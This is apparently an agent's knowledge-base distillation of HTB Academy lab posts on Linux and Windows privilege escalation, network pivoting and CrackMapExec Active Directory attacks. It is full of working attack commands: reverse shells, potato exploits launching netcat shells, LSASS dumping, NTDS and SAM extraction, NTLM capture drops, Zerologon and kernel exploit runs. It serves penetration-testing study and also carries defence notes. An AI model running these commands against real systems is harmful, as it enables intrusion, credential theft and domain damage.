- Recent 0-days: sudo -u#-1 bug (< 1.8.28), PolKit pwnkit CVE-2021-4034, Dirty Pipe (kernel 5.8-5.17), generic SUID-based exploit
- Skills assessment: hidden dotfiles, world-readable .bash_history -> password reuse (su), adm group log read, tomcat creds in .bak config -> Tomcat manager shell, sudo busctl -> pager shell escape
- Defence/MITRE: T1548.001, T1053.003, T1543.002, T1068; auditd/FIM detections
### Techniques, checks & commands
- Loot hunting
  - `grep -r 'HTB{' / 2>/dev/null` style recursive string search (swap for password/key/flag patterns)
  - `apt list --installed | grep python` for version inventory
  - `find / -type f -name 'wp-config.php' -exec grep -E 'DB_USER|DB_PASSWORD' {} + 2>/dev/null`
  - Config/backup sweep: `find / -type f \( -name "*.conf" -o -name "*.bak" -o -name "*.config" -o -name "*.xml" -o -name "config" \) -exec grep -H -i 'password' {} \; 2>/dev/null | grep <service>`
  - Hidden files in home (`.config/.flag*`), `find / -user <u> -exec ls -ldb {} \; 2>/dev/null` to list everything another user owns; look for world-readable `.bash_history` carrying typed passwords, then try `su - <user>` (password reuse)
- Environment / shell
  - `echo $PATH | awk -F':' '{print $NF}'` spot non-default PATH entries such as /tmp
  - Restricted shell escape when only builtins work: `echo "$(<file)"` replaces cat
- SUID/SGID
  - `find / -user root -perm -4000 -exec ls -ldb {} \; 2>/dev/null` ; SGID+SUID `-perm -6000`
  - Baseline diff trick: save known list to current.txt then `... | grep -vF -f <(awk '{print $9}' current.txt)` to isolate non-default SUID binaries (e.g. sed, facter); then GTFOBins
- sudo
  - `sudo -l`; GTFOBins on each allowed binary (openssl, busctl, ncdu, python3)
  - sudo `-u#-1` runas bug (sudo < 1.8.28): `sudo -u#-1 /bin/ncdu`, press `b` inside ncdu for shell
  - busctl via sudo: `sudo busctl --show-machine` then `!/bin/bash` in the pager
  - LD_PRELOAD with env_keep: compile `gcc -fPIC -shared -o root.so root.c -nostartfiles` (constructor that setuid(0)+shell), run `sudo LD_PRELOAD=/full/path/root.so <allowed binary>`
- Groups
  - `id`; adm -> read /var/log (`find /var/log -type f -exec grep flag {} \;`); also lxd/lxc, docker, disk groups
  - lxd: `lxc image import <img>.tar.gz --alias x; lxc init x privesc -c security.privileged=true; lxc config device add privesc host-root disk source=/ path=/mnt/root recursive=true; lxc start privesc; lxc exec privesc /bin/sh`
  - docker: `docker -H unix:///var/run/docker.sock run -v /:/mnt --rm -it ubuntu chroot /mnt bash`
- Capabilities: `getcap -r / 2>/dev/null`; cap_setuid on an interpreter (python/perl/vim) = setuid(0) shell
- Cron / timers
  - World-writable files: `find / -path /proc -prune -o -type f -perm -o+w 2>/dev/null`; writable script that root cron runs (backup.sh refreshed every ~2 min) -> append reverse shell `bash -i >& /dev/tcp/127.0.0.1/PORT 0>&1`; watch with pspy to confirm schedule
  - Wildcard/unquoted-path cron abuse noted in takeaways
- Logrotate: logrotten exploit (`gcc logrotten.c -o logrotten; ./logrotten -p ./payload <logfile>`), needs a writable log that logrotate rotates as root; keep writing to log to win race
- NFS: `showmount -e <ip>`; mount exports and look for no_root_squash/readable data
- Shared objects: `ldd <binary>`, `readelf -d`; hijack a missing/writable RPATH/RUNPATH library; Python library hijack: find module function via `grep -r "def virtual_memory" <dist-packages>/psutil`, check write bit on the module, inject os.system/setuid payload, run sudo-allowed script
- Kernel / CVE
  - `uname -r`, release file; match to public exploit, compile on target with gcc, run
  - PwnKit CVE-2021-4034: `gcc cve-2021-4034-poc.c -o poc; ./poc`
  - Dirty Pipe (5.8-5.17): compile script, `./exploit-1` or `./exploit-2 /usr/bin/sudo` against any SUID binary
  - GNU Screen 4.5.0 privesc script (ld.so.preload via screen logfile)
- Tomcat chain: service on 8080; creds left in a readable `.bak` of tomcat-users; manager access -> deploy WAR shell as tomcat user; upgrade TTY `python3 -c 'import pty; pty.spawn("/bin/bash")'`
- Defence signals: auditd execve with EUID 0/RUID user; FIM on /etc/crontab, cron.*, sudoers; periodic SUID audit
### Maps to
- cards/tech Tomcat manager WAR deploy (see `tech-java-jvm` skill) for the Tomcat foothold; otherwise infra-internal only (no web card).


## HTB Labs Part 22 - Pivoting, Tunneling, and Port Forwarding
source: https://3bdo-fathi.github.io/posts/htb-academy-part-22-pivoting-tunneling-and-port-forwarding/  ·  file: knowledge/3bdo-fathi/htb-academy/htb-academy-part-22-pivoting-tunneling-and-port-forwarding.md
relevance: infra-internal
### Topics (complete)
- Lab access conventions (ssh / xfreerdp)
- Networking behind pivoting: public vs private NIC, routing table reading (which NIC/gateway a packet takes)
- Dynamic port forwarding with SSH + SOCKS + proxychains (counting NICs via /sys/class/net)
- Remote/reverse port forwarding with SSH (pivot host IP choice, handler on 0.0.0.0)
- Meterpreter tunneling: msfvenom ELF payload, multi/handler, ping sweep post module, autoroute
- Socat redirection with reverse shell and bind shell (no SSH required)
- SSH for Windows: plink.exe (skipped in post)
- sshuttle transparent pivoting
- Web server pivoting with rpivot (Python 2.7 only; skipped)
- Windows netsh portproxy forwarding
- DNS tunneling with dnscat2 (+ PowerShell client)
- SOCKS5 tunneling with Chisel
- ICMP tunneling with ptunnel-ng (skipped; binary incompat)
- RDP + SOCKS tunneling with SocksOverRDP + Proxifier (multi-hop through DC; author recommends Ligolo-ng instead)
- Capstone: webshell -> creds in home dir -> SSH key -> ligolo pivot -> RDP -> LSASS dump -> pypykatz -> netsh portproxy 2nd hop -> third network
- MITRE T1090.001/.002, T1572; detections (DPI for tunnels, sustained SSH/SOCKS, host firewalls)
### Techniques, checks & commands
- Recon from a foothold
  - `ifconfig`/`ip a`, `route -n`/routing table (netmask match decides egress NIC), `ls /sys/class/net | wc -l`
  - ping sweep one-liner: `for i in {1..254} ;do (ping -c 1 172.16.5.$i | grep "bytes from" &) ;done`
  - Windows ping sweep: PowerShell loop `ping -n 1 -w 1000 $ip` matching "Reply from"; `msf: run post/multi/gather/ping_sweep RHOSTS=172.16.5.0/23`
  - A second NIC on a compromised host (look in ipconfig for another /24) = next hop; also check mapped network drives in Explorer "This PC"
- SSH tunnels
  - Dynamic SOCKS: `ssh -D 9050 user@pivot`, `proxychains` conf last lines `socks4 127.0.0.1 9050`; use `proxychains nmap -sT -Pn` (TCP connect only), `proxychains xfreerdp /v:<int-ip> /u:<u> /p:'<p>' /dynamic-resolution`
  - Local `-L lport:target:port`, remote `-R` (pivot -> attacker), confirm with `netstat -antp | grep 9050`
  - sshuttle: `sudo sshuttle -r user@pivot 172.16.5.0/23 -v` (no proxychains needed; ICMP/ping does not work through it)
- Metasploit
  - `msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=<atk> LPORT=8080 -f elf -o backupjob`; handler `use exploit/multi/handler; set lhost 0.0.0.0; set lport 8080`
  - `use post/multi/manage/autoroute; set SESSION 1; set SUBNET 172.16.5.0` or in-session `run autoroute -s 172.16.5.0/23`; then auxiliary/server/socks_proxy for proxychains
  - portfwd in meterpreter for single ports
- socat: reverse-shell redirector on pivot `socat TCP4-LISTEN:8080,fork TCP4:<attacker>:80`; bind-shell redirect `socat TCP4-LISTEN:8080,fork TCP4:<win-target>:8443`; catch with windows/x64/meterpreter/bind_tcp
- Windows native: `netsh.exe interface portproxy add v4tov4 listenport=8080 listenaddress=<pivot-ip> connectport=3389 connectaddress=172.16.5.19` ; verify `netsh.exe interface portproxy show v4tov4`; then `xfreerdp /v:<pivot>:8080`. Needs admin cmd.
- Chisel: pivot `./chisel server -v -p 1234 --socks5`; attacker `./chisel client -v <pivot>:1234 socks` (opens 127.0.0.1:1080); proxychains `socks5 127.0.0.1 1080`. Reverse mode variant: attacker `server --reverse`, pivot `client <atk>:port R:socks`
- dnscat2: server `sudo ruby dnscat2.rb --dns host=<ip>,port=53,domain=<dom> --no-cache` (prints pre-shared secret); client `Import-Module .\dnscat2.ps1; Start-Dnscat2 -DNSserver <ip> -Domain <dom> -PreSharedSecret <s> -Exec cmd`; in server `window -i 1`
- ptunnel-ng ICMP tunnel (needs matching binary build, root on both ends) — not reproduced in post
- SocksOverRDP: `regsvr32.exe SocksOverRDP-Plugin.dll` on hop-1, mstsc to hop-2, drop SocksOverRDP-Server.exe on hop-2; SOCKS listener appears on 127.0.0.1:1080 of hop-1 (`netstat -antb | findstr 1080`); Proxifier on hop-1 with a rule to that proxy for the next subnet. Requires AV exclusion (author disabled Defender real-time protection in lab - see floor flags). Author's recommendation: Ligolo-ng (agent on pivot, proxy on attacker, tun interface route -> direct tooling, multi-hop with listeners)
- Capstone flow to reuse as a checklist: webshell -> enumerate home dirs for ssh keys / notes / creds -> `chmod 600 id_rsa; ssh -i id_rsa user@host` -> `route -n` for new subnet -> tunnel -> nmap -sV on new host (-A -p 3389 for hostname banner) -> RDP with found creds -> check services running under domain accounts -> LSASS dump (Task Manager "Create dump file") -> exfil via upload server -> `pypykatz lsa minidump lsass.DMP | grep Password`, locate owner with `grep '<pw>' -B 2` -> new creds -> netsh portproxy to reach deeper subnet -> next hop RDP
- Simple file upload receiver on pivot for moving dumps between segments (python upload server + PowerShell WebClient.UploadFile), or `python3 -m http.server` and `wget`/`iwr -uri ... -outfile`
- Decision rules: SSH available -> -D/sshuttle; only HTTP/HTTPS egress -> chisel/rpivot; Windows pivot with admin -> netsh portproxy; only DNS egress -> dnscat2; only ICMP -> ptunnel-ng; RDP-only hops -> SocksOverRDP; many hops -> ligolo-ng
### Maps to
- No web card. Loosely supports SSRF follow-up (reaching internal hosts) only conceptually; infra-internal reference only.


## HTB Labs Part 21 - Windows Privilege Escalation
source: https://3bdo-fathi.github.io/posts/htb-academy-part-21-windows-privilege-escalation/  ·  file: knowledge/3bdo-fathi/htb-academy/htb-academy-part-21-windows-privilege-escalation.md
relevance: infra-internal
### Topics (complete)
- Situational awareness: ipconfig NICs, AppLocker effective policy
- Initial enumeration: whoami /priv (elevated vs normal token), Backup Operators members, port->PID->service mapping, logged-in users (query user)
- Communication with processes: netstat -ano -> service, named-pipe ACLs with accesschk
- SeImpersonate / SeAssignPrimaryToken (MSSQL xp_cmdshell shell -> potato)
- SeDebugPrivilege (procdump LSASS -> mimikatz)
- SeTakeOwnershipPrivilege (enable priv, takeown, icacls)
- Windows built-in groups: Backup Operators (SeBackupPrivilege), Event Log Readers, DnsAdmins, Print Operators (SeLoadDriverPrivilege + Capcom), Server Operators
- UAC bypass via DLL hijack of auto-elevating binary (SystemPropertiesAdvanced / srrstr.dll, UACME)
- Weak permissions: SharpUp audit, weak service binary ACL, modifiable service config (SERVICE_ALL_ACCESS)
- Kernel exploits: HiveNightmare CVE-2021-36934, CVE-2020-0668 service tracing, PrintNightmare CVE-2021-1675
- Vulnerable third-party services: Druva inSync 6.6.3 CVE-2020-5752
- Credential hunting: findstr over files, DPAPI-protected Import-Clixml, sticky notes plum.sqlite, unattend.xml
- Further credential theft: LaZagne, cmdkey /list, SharpChrome, SessionGopher
- Citrix breakout (kiosk escape via Paint file-open UNC path, SMB share tool delivery, PowerUp Write-UserAddMSI, Bypass-UAC)
- Interacting with users: malicious .scf file + Responder -> NTLMv2 -> hashcat -m 5600
- Pillaging: installed apps from registry, mRemoteNG confCons.xml decrypt, browser cookie theft (Firefox cookies.sqlite), restic backup repo restore -> SAM/SECURITY/SYSTEM -> secretsdump -> evil-winrm PtH
- Misc: Get-LocalUser cleartext in description, legacy OS (Server 2008 /sec:rdp, Sherlock, ms10_092_schelevator, meterpreter migrate to x64), Windows 7 desktop
- Capstones: web "connection tester" command injection on IIS -> hotfix listing (wmic qfe) -> JuicyPotato with CLSID; unattend.xml domain admin creds; BITS CVE-2020-0787 arbitrary file move exploit (Win10 1909, build 18363); disabled local admin hash via reg save + secretsdump + hashcat -m 1000
- MITRE T1548.002, T1543.003, T1134, T1053.005; CWE-269/428/732; Sysmon detections
### Techniques, checks & commands
- Situational awareness / enumeration
  - `ipconfig /all`, `whoami /priv` (run elevated AND non-elevated; token differs), `whoami /groups`, `net localgroup "Backup Operators"`, `net localgroup Administrators`, `query user`, `systeminfo`, `[environment]::OSVersion.Version` (build number picks the exploit), `wmic qfe list brief /format:table` (installed KBs), `wmic product get name` (installed software), registry Uninstall keys (HKLM + Wow6432Node) via Get-ItemProperty
  - AppLocker: `Get-AppLockerPolicy -Effective | select -ExpandProperty RuleCollections` (look for Deny rules; powershell_ise, cmd)
  - Port -> process: `netstat -ano | findstr 8080`, then `Get-WmiObject -Query "SELECT * FROM Win32_Service WHERE ProcessId = <pid>" | Select Name,DisplayName` or `get-process -Id <pid>`
  - Named pipe ACLs: `accesschk.exe -accepteula -w \pipe\<name> -v` (WRITE_DAC on pipe = takeover candidate); services: `accesschk.exe /accepteula -quvcw <svc>` (SERVICE_ALL_ACCESS for Authenticated Users)
  - Service ACL/start rights: `sc.exe sdshow <svc>`, `sc qc <svc>` (run-as account, binpath)
  - Event logs for creds on command lines: `wevtutil qe Security /rd:true /f:text | Select-String "/user"`
- Token privileges
  - SeImpersonate/SeAssignPrimaryToken: get service-context shell (e.g. MSSQL: `python3 mssqlclient.py <user>@<ip> -windows-auth`, `enable_xp_cmdshell`, `xp_cmdshell powershell -e <b64>`), `whoami /priv`, then PrintSpoofer (`-c "nc.exe <ip> <port> -e cmd"`) or JuicyPotato `-l <port> -p cmd.exe -a "/c nc.exe <ip> <port> -e cmd.exe" -t * -c "{CLSID}"` (CLSID list per OS; PrintSpoofer does not take CLSIDs; JuicyPotato fails on newer Win10 1809+/Server2019 -> RoguePotato/PrintSpoofer/GodPotato)
  - SeDebug: `procdump.exe -accepteula -ma lsass.exe lsass.dmp`, then `mimikatz: log; sekurlsa::minidump lsass.dmp; sekurlsa::logonpasswords`, or offline `pypykatz lsa minidump`
  - SeTakeOwnership: priv listed but Disabled -> `Import-Module .\Enable-Privilege.ps1` / EnableAllTokenPrivs.ps1; `cmd /c dir /q <dir>` for owner; `takeown /f <file>`; `icacls <file> /grant <user>:F`; targets: web.config, KeePass db, unattend, SAM backups
  - SeBackup (Backup Operators): import SeBackupPrivilegeUtils.dll + CmdLets.dll; `Copy-FileSeBackupPrivilege <src> <dst>`; also `reg save HKLM\SAM|SECURITY|SYSTEM` then `secretsdump.py -system SYSTEM -security SECURITY -sam SAM local`; NTDS.dit via diskshadow on DC
  - SeLoadDriver (Print Operators): EnableSeLoadDriverPrivilege.exe + ExploitCapcom.exe -> SYSTEM cmd (redirect output to file; pre-registry-reference step noted in module)
- Group abuse
  - DnsAdmins: `msfvenom -p windows/x64/exec cmd='net group "domain admins" <user> /add /domain' -f dll -o adduser.dll`; `dnscmd.exe /config /serverlevelplugindll C:\path\adduser.dll`; check restart right `sc.exe sdshow DNS` (RPWP), `sc stop dns; sc start dns`; relog; cleanup registry value afterward
  - Server Operators: `sc qc <SYSTEM service>`; `sc config <svc> binPath= "cmd /c net localgroup Administrators <user> /add"`; `sc start <svc>` (start "fails" but command runs); relog
  - Event Log Readers: query Security log for process-creation command lines containing creds
- UAC bypass: confirm build; DLL hijack of 32-bit auto-elevating `SystemPropertiesAdvanced.exe` (C:\Windows\SysWOW64) looking for `srrstr.dll` in each PATH dir (use user-writable `%LOCALAPPDATA%\Microsoft\WindowsApps`); `msfvenom -p windows/shell_reverse_tcp ... -f dll > srrstr.dll`; UACME catalogue by build; PowerShell Bypass-UAC `-Method UacMethodSysprep`
- Weak permissions
  - `SharpUp.exe audit` flags modifiable service binaries, modifiable service configs, unquoted paths, AlwaysInstallElevated, modifiable autoruns
  - Service binary: `icacls "<path>.exe"` (Everyone/Authenticated Users F/M), replace with payload, `sc start <svc>`; or `sc config <svc> binpath= "cmd /c net localgroup administrators <user> /add"`, stop/start, relog
  - Also unquoted service path, AlwaysInstallElevated (HKLM+HKCU = 1, `msiexec /quiet /qn /i`), registry autoruns, scheduled tasks with writable targets
- Kernel / CVE
  - HiveNightmare CVE-2021-36934: any user reads SAM/SYSTEM from shadow copies -> hashes -> `smbclient.py DOMAIN/administrator@<ip> -hashes :<nt>` -> `use C$` / `get`; check `icacls C:\Windows\System32\config\sam` for BUILTIN\Users read
  - CVE-2020-0668 (service tracing): exploit rewrites ACL of a target service binary to your payload's perms; need 2 copies of payload; overwrite e.g. Mozilla Maintenance service exe, `net start MozillaMaintenance`
  - PrintNightmare CVE-2021-1675: check `ls \\localhost\pipe\spoolss`; `Set-ExecutionPolicy Bypass -Scope Process`; `Invoke-Nightmare -NewUser <u> -NewPassword <p> -DriverName <n>` (creates local admin; RDP in)
  - Old hosts: Sherlock `Find-AllVulns`, Windows-Exploit-Suggester on `systeminfo`; MS10-092 schelevator needs x64 meterpreter (`migrate <pid>` of an x64 process first); smb_delivery module for initial shell; RDP to 2008 with `xfreerdp ... /sec:rdp`
  - BITS CVE-2020-0787 (Win10 1909, build 18363): BitsArbitraryFileMoveExploit.exe -> SYSTEM cmd
- Third-party services: Druva inSync 6.6.3 listens 127.0.0.1:6064 (CVE-2020-5752, command exec via RPC); exploit script wraps reverse shell (Invoke-PowerShellTcp) — enumerate installed software versions against public CVEs
- Credential hunting (Windows)
  - `findstr /SIM /C:"password" *.txt *.ini *.cfg *.config *.xml` (from C:\Users, also C:\inetpub); `Get-ChildItem -Path C:\ -Recurse -Force -EA SilentlyContinue | Select-String -Pattern "<user>"`; PowerShell history `(Get-PSReadLineOption).HistorySavePath`
  - unattend.xml / sysprep: `C:\Windows\Panther\unattend.xml`, `C:\Windows\system32\sysprep\`
  - DPAPI/Clixml: `$c = Import-Clixml C:\scripts\pass.xml; $c.GetNetworkCredential().Password` (only same user+host)
  - StickyNotes: `...\Packages\Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe\LocalState\plum.sqlite` via PSSQLite `Invoke-SqliteQuery -Database $db -Query "SELECT Text FROM Note" | ft -wrap`
  - `.\lazagne.exe all`; `cmdkey /list` (stored RDP creds -> `runas /savecred`); `SharpChrome.exe logins /unprotect`; `Import-Module SessionGopher.ps1; Invoke-SessionGopher -Target <host>` (PuTTY, WinSCP, FileZilla, RDP .rdp/.ppk); mRemoteNG `%APPDATA%\mRemoteNG\confCons.xml` + mremoteng_decrypt.py -s <b64>; `Get-LocalUser` descriptions; `reg query HKLM /f password /t REG_SZ /s`
  - Browser cookie theft: copy `%APPDATA%\Mozilla\Firefox\Profiles\*.default-release\cookies.sqlite`, parse offline (cookieextractor.py --host <h> --cookie d), replay cookie in another browser to take over session (note: cookie value `d` for Slack-style token) — Chrome: SharpChrome cookies
  - Backups: find restic/backup repos (`restic.exe -r <repo> snapshots`, `$env:RESTIC_PASSWORD=`, `restore <id> --target C:\Restore`) containing C:\Windows\System32\config -> offline hash extraction
- NTLM capture: place `@<name>.scf` ([Shell] Command=2, IconFile=\\<attacker>\share\legit.ico) in a writable share/folder users browse; `sudo responder -w -v -I <iface>`; crack `hashcat -m 5600 hash.txt rockyou.txt`; also .lnk / desktop.ini variants (SCF may be blocked on Server 2019+; use .lnk)
- Offline hash handling: `hashcat -m 1000` NTLM; PtH `evil-winrm -i <ip> -u administrator -H <nt>`; disabled local admin accounts worth reporting (shared local admin pw reuse)
- Citrix / kiosk breakout checklist: restricted Explorer -> use any file dialog (Paint/Notepad Open) and type UNC path `\\127.0.0.1\c$\users\<u>` with "All Files"; reach attacker SMB share (`smbserver.py -smb2support share $(pwd)`); run exe from share ("Run"), `powershell -ep bypass`, `xcopy \\<ip>\share\* .\`; PowerUp `Write-UserAddMSI` -> UserAdd.msi (AlwaysInstallElevated-style) to add admin; `runas /user:<u> powershell`; Bypass-UAC. Other kiosk escapes: shortcut/Ctrl-O dialogs, Sticky Keys, URL handlers, Help links.
- Windows web-exposed command injection capstone (web-relevant): ping-style "connection tester" concatenating input into `ping <input>`; accepted `-n 1` suffix proves Windows argv + unsanitised concat; `127.0.0.1 -n 1 && whoami` showed IIS apppool identity; `&& wmic qfe list brief /format:table` for patch level; `&& powershell -e <b64 revshell>` for a shell; then `whoami /priv` -> SeImpersonatePrivilege (typical for IIS apppool/service accounts) -> potato to SYSTEM
- File transfer helpers on Windows: `iwr -uri http://<ip>:8080/f -outfile f`, python http.server, simple python upload server + `WebClient.UploadFile`, SMB share from impacket smbserver
- Defence/detection: Sysmon 1 (child procs of SYSTEM services), 12/13 (Run & UAC registry keys), audit service file perms, restrict Backup/Server/Print Operators, patch HiveNightmare/PrintNightmare
### Maps to
- `command-injection` card (capstone ping injection; mostly already covered); otherwise infra-internal reference only. Skills: none beyond `rce` for the web entry.


## HTB Labs Part 34 - Using CrackMapExec
source: https://3bdo-fathi.github.io/posts/htb-academy-part-34-using-crackmapexec/  ·  file: knowledge/3bdo-fathi/htb-academy/htb-academy-part-34-using-crackmapexec.md
relevance: infra-internal
### Topics (complete)
- CME basics: protocols (smb, ldap, winrm, mssql, rdp, ssh), `--local-auth`, `--ntds`, listing modules (`-M <mod> --options`, e.g. zerologon)
- Basic SMB recon (host name, domain, OS build, SMB signing)
- NULL/anonymous sessions: `--users`, `--pass-pol`, `--shares`; passwords in user descriptions
- Password spraying (smb/winrm/mssql, `--continue-on-success`, STATUS_PASSWORD_MUST_CHANGE, domain vs local MSSQL auth)
- ASREPRoast (ldap `--asreproast`, hashcat 18200)
- GPP passwords (`-M gpp_password`)
- Working with modules (`-M user-desc`, logs in ~/.nxc/logs)
- MSSQL enumeration/attacks: `-q` queries, `-M mssql_priv` (impersonation privesc/rollback), `-x` command exec
- Kerberoasting (ldap `--kerberoasting`, hashcat 13100, /etc/hosts for DC FQDN)
- SMB spidering (`--spider <share> --pattern`, `-M spider_plus`, `--get-file`)
- Proxychains with CME: ligolo-ng vs chisel (reverse SOCKS), CME to upload+execute agent (`--put-file`, `-x`)
- Stealing hashes: `-M slinky` (LNK drop, CLEANUP=YES), `-M drop-sc` (.searchConnector-ms), Responder, `--gen-relay-list` + ntlmrelayx
- Mapping/enumeration with SMB: `--loggedon-users`, `--computers`, `--disks`, `--rid-brute` (default 4000)
- LDAP & RDP enumeration: `--password-not-required`, `--gmsa`, `rdp --screenshot`
- Local admin token filter: LocalAccountTokenFilterPolicy via reg add for non-RID-500 local admins
- WinRM/SMB/SSH exec (`-x` cmd, `-X` PowerShell), SSH key-file auth, exfil via SMB share
- Finding secrets: `--sam`, `--ntds` (+ `--user`), logs in ~/.nxc/logs, pass-the-hash `-H`
- C2 sessions + BloodHound integration (skipped in post)
- Popular modules: get-network (DNS records), keepass_discover, keepass_trigger (ADD/RESTART/POLL export)
- Vulnerability scan modules: zerologon, petitpotam, nopac (zerologon exploit then `--ntds` with DC machine acct)
- Custom CME modules, additional functionality, CMEDB (skipped)
- Kerberos auth: `--kerberos`, getTGT.py + `KRB5CCNAME`, `--use-kcache`
- Capstone: SOCKS pivot (chisel) -> anonymous `--rid-brute 10000` -> AS-REP roast userlist -> Kerberoast -> share spider -> creds file -> MSSQL impersonation -> DB creds table -> spray -> drop-sc coercion -> crack -> `--gmsa` -> PtH to host -> KeePass trigger -> spray -> ccache file in share -> `--use-kcache --ntds` -> admin PtH
- Defence: SMB signing, LAPS, 4624 type-3 bursts; MITRE T1021.002, T1078, T1003
### Techniques, checks & commands
- Recon/enum
  - `crackmapexec smb <ip>` (name, domain, OS, signing); `crackmapexec smb <cidr> --gen-relay-list relay.txt` (hosts with signing off)
  - Null session: `-u '' -p '' --users | tail -n +5 | awk '{print $5}' > userslist.txt`; `--pass-pol` (lockout threshold before spraying); `--shares`; `--rid-brute [max]` (default 4000; set 10000 for big domains; parse `| awk '{print $6}' | cut -d '\' -f2`)
  - With creds: `--loggedon-users`, `--computers`, `--disks`, `--groups`, `--sessions`; ldap `-M user-desc [-o KEYWORD=IP]` (descriptions often hold passwords; full output in ~/.nxc/logs), `-M get-network -o ALL=true` (AD DNS), `--password-not-required`, `--gmsa` (read gMSA hash if allowed), `-M adcs`, `--trusted-for-delegation` (not in post, standard)
  - GPP: `smb -M gpp_password` (SYSVOL cpassword decrypt)
- Spraying (respect lockout; this is auth testing, in scope only)
  - `crackmapexec smb <ip> -u users.txt -p 'Pass' --continue-on-success | grep '[+]'`; `STATUS_PASSWORD_MUST_CHANGE` = valid creds expired; try same list against winrm, mssql, mssql `--local-auth`; pattern passwords generated with `seq -w 1 99`
  - Reused password families across hosts (intern1..33 all `Welcome1` found in a DB table)
- Roasting
  - `crackmapexec ldap <dc> -u <u> -p <p> -d <fqdn> --asreproast out.txt` -> `hashcat -m 18200 out.txt rockyou.txt`; can also AS-REP roast with a bare user list and empty pw (`-u users.txt -p ''`)
  - `crackmapexec ldap <fqdn> -u <u> -p <p> --kerberoasting out.txt` -> `hashcat -m 13100`; add `<ip> dc01.<dom> <dom>` to /etc/hosts first
- Shares
  - `--shares` (READ/WRITE column), `--spider <share> --pattern txt`, `-M spider_plus -o EXCLUDE_DIR=IPC$,print$,NETLOGON,SYSVOL`, `--share <name> --get-file <remote> <local>`, `--put-file <local> \\Windows\\Temp\\x.exe`
- MSSQL
  - `-q "SELECT name FROM master.dbo.sysdatabases"`, `-q "SELECT table_name FROM <db>.INFORMATION_SCHEMA.TABLES"`, `-M mssql_priv` (check) then `-o ACTION=privesc` (impersonation chain) and `ACTION=rollback` to restore; `-x '<cmd>'` runs via xp_cmdshell; `--local-auth` for SQL logins
- Hash capture / relay
  - `-M slinky -o SERVER=<atk> NAME=important` into a writable share (clean with `CLEANUP=YES`), `-M drop-sc -o URL=\\\\<atk>\\secret SHARE=<share> FILENAME=secret` (searchConnector-ms; works when LNK blocked); `sudo responder -I <iface>`; crack with `hashcat -m 5600`
  - Relay instead of crack: `sudo ntlmrelayx.py -tf relay.txt -smb2support --no-http`, then PtH with the dumped admin hash (`evil-winrm -i <ip> -u administrator -H <nt>`)
- Execution & lateral movement
  - `-x '<cmd>'` (cmd) / `-X '<ps>'` (PowerShell) over smb/winrm/mssql/ssh; if local non-RID500 admin gets no exec: `reg add HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v LocalAccountTokenFilterPolicy /t REG_DWORD /d 1 /f` (needs RID-500 admin); `winrm` may work where `smb -x` is denied; ssh `--key-file <k> -p ""`
  - `crackmapexec rdp <ip> -u u -p p --screenshot`
  - PtH everywhere: `-H <NT>`; machine/gMSA accounts end with `$` (quote in shell)
- Secrets
  - `--sam` (local), `--lsa`, `--ntds` (DC; `--user Administrator` to limit); `-M keepass_discover` -> `-M keepass_trigger -o ACTION=ADD KEEPASS_CONFIG_PATH=C:/Users/<u>/AppData/Roaming/KeePass/KeePass.config.xml` -> `ACTION=RESTART` -> `ACTION=POLL` (export lands /tmp/export.xml; grep -i password -A1) — modifies victim KeePass config: invasive, restore afterwards
  - Credential material in shares: ccache files (`--spider <share> --pattern ccache`), `export KRB5CCNAME=<file>`, `--use-kcache`
- Kerberos: `--kerberos` (needs FQDN/hosts), `getTGT.py <dom>/<u>:'<p>' -dc-ip <ip>` -> `export KRB5CCNAME=$(pwd)/u.ccache` -> `crackmapexec ldap|mssql|smb <host> --use-kcache ...`
- Vulns: `-M zerologon` (detect), `-M petitpotam`, `-M nopac`; Zerologon exploit resets DC machine password (DESTRUCTIVE to domain health; lab only) then `-u 'DC01$' -p '' --ntds`
- Pivoting with CME
  - ligolo-ng: `sudo ip tuntap add user <u> mode tun ligolo; sudo ip link set ligolo up; sudo ip route add <subnet> dev ligolo; ./proxy -selfcert`; deliver agent with `--put-file agent.exe \\Windows\\Temp\\agent.exe` then `-x "C:\Windows\Temp\agent.exe -connect <atk>:11601 -ignore-cert"`; in proxy: `session`, `1`, `start`
  - chisel: attacker `./chisel server --reverse`; target `chisel.exe client <atk>:8080 R:socks`; proxychains `socks5 127.0.0.1 1080`; run `sudo proxychains -q crackmapexec ...` (sudo needed)
- Misc: CME is now NetExec (`nxc`); logs ~/.nxc/logs; DB via `cmedb`; custom modules in python; BloodHound ingestion `--bloodhound -ns <ip> -c all`
- Defence: enforce SMB signing, LAPS, disable LM/NTLM relay paths, block outbound SMB, monitor Event 4624 type 3 bursts, alert on slinky/searchConnector files in shares, restrict gMSA read, remove passwords from AD descriptions/GPP/shares, rotate Kerberos ccaches
### Maps to
- Infra-internal (AD) only; no web card. Closest tie: password spraying hygiene (`rate-limit-bypass`, `ato`) only conceptually.

## Bucket summary (htb-infra-c)
- posts covered: 4/4 (all fully read in chunks)
- new-card candidates: none for web cards; infra-internal topics with no card (Linux/Windows local privesc checklists, AD attack with CME/NetExec, pivoting/tunneling toolkit: ssh -D/sshuttle/chisel/ligolo/netsh/dnscat2/SocksOverRDP) — suggest one tech/ infra reference if the integrator wants an infra shelf; SCF/LNK/searchConnector-ms NTLM capture is a possible recon-tooling card
- arsenal candidates: none (all textbook lab walkthroughs, no real-world bug)
- floor flags: LSASS dumping/credential extraction (mimikatz, procdump, pypykatz, secretsdump, --ntds, --sam) = reference-only; disabling Windows Defender real-time protection (Part 22 SocksOverRDP section) = reference-only; Zerologon exploit resets DC machine account password (domain-breaking) = reference-only; DnsAdmins DLL load / sc config binpath service takeover / PrintNightmare adding admin users / AD group changes = state-changing, reference-only; KeePass config modification (keepass_trigger), NTLM relay and hash-capture file drops in shares (slinky/drop-sc/SCF) = attack on real users' creds, reference-only; password spraying = lockout/DoS risk, reference-only; reuse of discovered credentials to authenticate elsewhere violates Floor 3 (report, never reuse); lab flags/credentials in post intentionally omitted from this distillation

---

## Completeness-pass additions (2026-12-15)

> Items a second, independent pass found missing from the first distillation (checked against the source posts' headings and command blocks).

###HTB Labs Part 12 — Active Directory Enumeration and Attacks
source: https://3bdo-fathi.github.io/posts/htb-academy-part-12-active-directory-enumeration-and-attacks/
- [Domain Admins membership via LDAP] `ldapsearch -x -H ldap://<dc> -D "DOM\\user" -w '<pw>' -b "DC=x,DC=local" "(&(objectCategory=person)(memberOf=CN=Domain Admins,CN=Users,DC=x,DC=local))" sAMAccountName` lists Domain Admins members from Linux with any valid domain credential.
